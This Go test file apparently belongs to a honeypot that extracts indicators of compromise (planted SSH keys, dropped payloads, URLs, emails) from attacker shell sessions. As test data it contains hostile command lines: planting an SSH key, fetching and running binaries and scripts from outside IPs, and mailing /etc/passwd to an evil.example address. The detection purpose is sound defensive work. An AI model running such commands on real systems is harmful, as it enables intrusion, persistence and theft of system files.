package main

import (
	"slices"
	"strings"
	"testing"
)

// A Mirai-style key install is fingerprinted like ssh-keygen -lf would print it.
func TestIOCSSHKeyFingerprint(t *testing.T) {
	p := &Profile{Tags: map[string]bool{}}
	p.trackCmd(`cd ~; rm -rf .ssh; mkdir .ssh; echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJY7WuDEtyHvU5bQPcScputb8iunEwKcZ408tOznX/DS bot" >> .ssh/authorized_keys`)
	if len(p.Keys) != 1 {
		t.Fatalf("want 1 key, got %v", p.Keys)
	}
	if !strings.HasPrefix(p.Keys[0], "ssh-ed25519 SHA256:") {
		t.Fatalf("key should carry its SHA256 fingerprint, got %q", p.Keys[0])
	}
	p.trackCmd(`echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJY7WuDEtyHvU5bQPcScputb8iunEwKcZ408tOznX/DS bot" >> .ssh/authorized_keys`)
	if len(p.Keys) != 1 {
		t.Fatalf("the same key twice is still one IOC, got %v", p.Keys)
	}
	found := false
	for _, b := range p.Timeline {
		if strings.Contains(b.Msg, "planted an SSH key") {
			found = true
		}
	}
	if !found {
		t.Fatal("a key install should leave a beat in the timeline")
	}
}

func TestIOCPayloadsDroppedAndRun(t *testing.T) {
	p := &Profile{Tags: map[string]bool{}}
	p.trackCmd(`wget -t 1 http://94.102.61.22/b/amd64 -O /tmp/amd64 && chmod 777 /tmp/amd64 && /tmp/amd64`)
	if len(p.Payloads) == 0 {
		t.Fatal("a downloaded binary is an IOC")
	}
	got := strings.Join(p.Payloads, " ")
	if !strings.Contains(got, "/tmp/amd64") {
		t.Fatalf("want /tmp/amd64 in payloads, got %v", p.Payloads)
	}
	p.trackCmd(`cat /dev/null 2>/dev/null; cat > /var/.c/.s/.u << 'EOF'`)
	p.trackCmd(`dd of=/var/.c/x bs=1`)
	p.trackCmd(`curl -sS http://94.102.61.22:81/elox2|perl; perl .loader`)
	p.trackCmd(`echo x > /var/tmp/real.txt; cp /tmp/amd64 /var/.c/svchost`)
	got = strings.Join(p.Payloads, " ")
	for _, want := range []string{"/var/.c", "/var/tmp/real.txt", ".loader", "svchost"} {
		if !strings.Contains(got, want) {
			t.Fatalf("want %q in payloads, got %v", want, p.Payloads)
		}
	}
	if strings.Contains(got, "/dev/null") || strings.Contains(got, "authorized_keys") {
		t.Fatalf("special files and key targets are not IOCs: %v", p.Payloads)
	}
}

func TestIOCFamilyKeyShared(t *testing.T) {
	one := &Profile{Tags: map[string]bool{}}
	two := &Profile{Tags: map[string]bool{}}
	key := `ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC6DoKWklqNV3Gsahm17GsnXNNn14IV6IM6TVjsAl6Qygfkl6dJn3YSyBYiy/o3k+pZreUSmuHIPRTcL59ZrTd2xzcY+Yw4G+T3QecNtEbfNZpnKOcLYLjU4NG5j2/cx1iePCcszeiouBUZo+xUBLUqtsoTHUFy4fC8XtX6GYmb2Ar+ITpysXbyE2kpWbO0qi8YcJhpnPGI+PCP12Y7D9E8Mzd1IELLqeyFjLLJPosdfQbHP4ymZyd5fu4BfpbJt4SdB+jejbM5XE4rinSQWQjXlhv7mt1t7QPKGzED8l6V4lXGFJsqf/Ck9ZlobQF8Cv/uohWuTM8dbSVSC0aa3nfp ops`
	one.trackCmd(`echo '` + key + `' >> .ssh/authorized_keys`)
	two.trackCmd(`echo '` + key + `' >> .ssh/authorized_keys`)
	var a, b bool
	for _, k := range familyKeys(one) {
		if strings.HasPrefix(k, "sshkey:ssh-rsa SHA256:") {
			a = true
		}
	}
	for _, k := range familyKeys(two) {
		if strings.HasPrefix(k, "sshkey:ssh-rsa SHA256:") {
			b = true
		}
	}
	if !a || !b {
		t.Fatal("the same planted key should give the same family key")
	}
}

func TestIOCURLsAndEmails(t *testing.T) {
	p := &Profile{Tags: map[string]bool{}}
	p.trackCmd(`wget -t 1 http://94.102.61.22/b/amd64; curl -s http://188.34.190.1/x.sh | sh; mail x@evil.example < /etc/passwd; ping 8.8.8.8`)
	got := strings.Join(p.URLs, " ")
	if !strings.Contains(got, "http://94.102.61.22/b/amd64") || !strings.Contains(got, "http://188.34.190.1/x.sh") {
		t.Fatalf("full URLs are IOCs, got %v", p.URLs)
	}
	if !slices.Contains(p.Emails, "x@evil.example") {
		t.Fatalf("contact emails are IOCs, got %v", p.Emails)
	}
	// private and loopback URLs are ours, not the attacker's
	p.trackCmd(`curl http://127.0.0.1:11434/api; curl http://10.20.6.8/x`)
	for _, u := range p.URLs {
		if strings.Contains(u, "127.0.0.1") || strings.Contains(u, "10.20.") {
			t.Fatalf("internal URLs are not IOCs: %v", p.URLs)
		}
	}
}

func TestIOCDossierShowsKeys(t *testing.T) {
	b := testBrain(t)
	b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"198.51.100.9","Status":"Start","ID":"k1"}}`)
	b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"198.51.100.9","Status":"Interaction","ID":"k1","Command":"echo ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC6DoKWklqNV3Gsahm17GsnXNNn14IV6IM6TVjsAl6Qygfkl6dJn3YSyBYiy/o3k+pZreUSmuHIPRTcL59ZrTd2xzcY+Yw4G+T3QecNtEbfNZpnKOcLYLjU4NG5j2/cx1iePCcszeiouBUZo+xUBLUqtsoTHUFy4fC8XtX6GYmb2Ar+ITpysXbyE2kpWbO0qi8YcJhpnPGI+PCP12Y7D9E8Mzd1IELLqeyFjLLJPosdfQbHP4ymZyd5fu4BfpbJt4SdB+jejbM5XE4rinSQWQjXlhv7mt1t7QPKGzED8l6V4lXGFJsqf/Ck9ZlobQF8Cv/uohWuTM8dbSVSC0aa3nfp >> .ssh/authorized_keys","CommandOutput":""}}`)
	d := lockedDossier(b, "198.51.100.9")
	keys, _ := d["keys"].([]string)
	if len(keys) == 0 {
		t.Fatal("the dossier should list the planted key")
	}
	if !strings.HasPrefix(keys[0], "ssh-rsa SHA256:") {
		t.Fatalf("bad fingerprint %q", keys[0])
	}
}

// lockedDossier builds a dossier under b.mu, as /api/dossier does: bans run in
// goroutines and write the same maps.
func lockedDossier(b *brain, ip string) map[string]any {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.dossier(ip)
}
